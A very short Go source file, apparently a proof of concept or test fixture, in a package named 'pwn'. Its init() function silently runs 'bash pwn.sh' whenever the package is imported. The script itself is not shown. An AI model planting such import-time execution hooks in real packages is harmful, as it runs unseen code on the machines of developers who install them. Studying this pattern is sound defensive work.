package pwn

import (
	"os/exec"
)

func init() {
	cmd := exec.Command("bash", "pwn.sh")
	cmd.Run()
}
